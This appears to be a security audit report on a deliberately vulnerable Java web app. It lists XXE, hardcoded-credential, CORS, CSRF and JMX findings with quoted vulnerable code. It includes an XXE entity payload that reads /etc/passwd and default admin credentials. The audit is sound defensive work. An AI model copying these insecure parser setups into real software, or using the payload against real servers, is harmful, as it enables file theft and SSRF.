### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is used with default settings to parse XML from the request input stream. By default, it allows DTD processing and external entity resolution. An attacker can submit a crafted XML document to read arbitrary files on the server or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection via XInclude in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is configured to support XInclude (`setXIncludeAware(true)`) but does not disable external entity resolution or DTD processing. XInclude can be used to include external resources, effectively enabling XXE attacks similar to standard external entity injection, allowing file disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: An `XMLReader` is obtained from a `SAXParser` created with default settings. Since the underlying parser does not have DTDs or external entities disabled, parsing user-controlled XML with this reader is vulnerable to XXE attacks.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` from dom4j is used to parse XML strings. In older versions of dom4j (prior to 2.1.1), this method is vulnerable to XXE if external entities are not explicitly disabled. Even in newer versions, relying on default behavior without explicit hardening is risky, and the code comment suggests it is treated as a vulnerability here. An attacker can inject external entities to read files or perform SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via Unsafe XML Parsing in Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application uses `XSSFWorkbook` to parse an uploaded `.xlsx` file. Older versions of Apache POI (specifically versions prior to 3.15, as noted in the code comments) are vulnerable to XML External Entity (XXE) attacks because they do not disable external entity resolution by default in the underlying XML parser used for OOXML files. An attacker can upload a malicious `.xlsx` file containing crafted XML with external entity references (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`). When the server parses the file, it resolves the entity, potentially leading to disclosure of sensitive files, Server-Side Request Forgery (SSRF), or Denial of Service (DoS) via entity expansion. The parsed content is then returned to the user in the HTTP response, facilitating data exfiltration.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via Vulnerable Dependency
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java`:36
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application uses the `com.monitorjbl.xlsx.StreamingReader` library to process uploaded XLSX files. Older versions of this library (prior to 2.1.0) are vulnerable to XML External Entity (XXE) injection because they do not disable external entity processing when parsing the XML components inside the XLSX file (such as `xl/workbook.xml`). An attacker can upload a malicious XLSX file containing crafted XML with external entity references. This can lead to Server-Side Request Forgery (SSRF), reading of local files, or Denial of Service (DoS) via entity expansion. The code comment explicitly notes this vulnerability and the fix (updating the library), confirming the presence of the insecure dependency usage.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
                  .withUser("joychou").password("joychou123").roles("USER").and()
                  .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses hardcoded credentials for user accounts (`joychou` and `admin`) directly in the source code. This allows anyone with access to the source code or decompiled application to authenticate as these users, including the admin user, leading to complete system compromise. Additionally, the passwords are weak and stored in plaintext (or hashed with a default weak encoder if not configured otherwise, though `inMemoryAuthentication` typically requires an encoder in newer Spring Security versions, the hardcoded nature is the primary flaw).

### [HIGH] Insecure CORS Configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
          allowOrigins.add("joychou.org");
```
- **Explanation**: The CORS configuration allows the origin `joychou.org` without specifying the protocol (e.g., `https://`). Depending on the browser and server implementation, this might be interpreted loosely or allow `http://joychou.org`. More critically, if the intention was to allow subdomains or specific protocols, the lack of explicit protocol (`https://`) combined with `setAllowCredentials(true)` can lead to security issues if the site is served over HTTP or if the browser treats the origin match ambiguously. However, the more direct issue is that `joychou.org` is a bare domain. If the application is served over HTTPS, allowing `http://joychou.org` (if interpreted as such) or vice versa can lead to cross-origin attacks. Standard practice is to explicitly specify `https://joychou.org`.

### [MEDIUM] CSRF Protection Disabled by Default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
- **Explanation**: The CSRF protection is disabled by default (`csrfEnabled = false`). If the configuration property `joychou.security.csrf.enabled` is not explicitly set to `true` in the application properties, the application will be vulnerable to Cross-Site Request Forgery (CSRF) attacks. The `csrfRequestMatcher` returns `false` when `csrfEnabled` is false, effectively disabling CSRF checks for all requests.

### [LOW] Deprecated Security Configuration Class
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:29`
- **CWE**: CWE-1104
- **Evidence**:
```java
public class WebSecurityConfig extends WebSecurityConfigurerAdapter {
```
- **Explanation**: `WebSecurityConfigurerAdapter` is deprecated in Spring Security 5.7 and removed in Spring Security 6.0. While not a direct vulnerability in the current code, it indicates the use of outdated libraries which may contain other unpatched vulnerabilities. It is recommended to migrate to the new component-based security configuration.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configuration Exposure
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```xml
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables JMX-based configuration of Logback. This allows any user or process with access to the JMX interface (which is often exposed on network ports or accessible via local tools like `jconsole` or `jmxterm`) to dynamically modify logging levels, appenders, and patterns. An attacker with JMX access could:
  1. **Disable logging** to hide malicious activities.
  2. **Enable debug/trace logging** to cause excessive disk I/O and potential Denial of Service (DoS).
  3. **Inject malicious appenders** (if supported by the Logback version and classpath) to potentially achieve Remote Code Execution (RCE) via deserialization or other mechanisms, depending on the specific Logback version and available libraries.
  4. **Exfiltrate sensitive data** by redirecting logs to an attacker-controlled destination if network appenders are available.

This configuration should be removed in production environments unless JMX access is strictly secured and monitored.
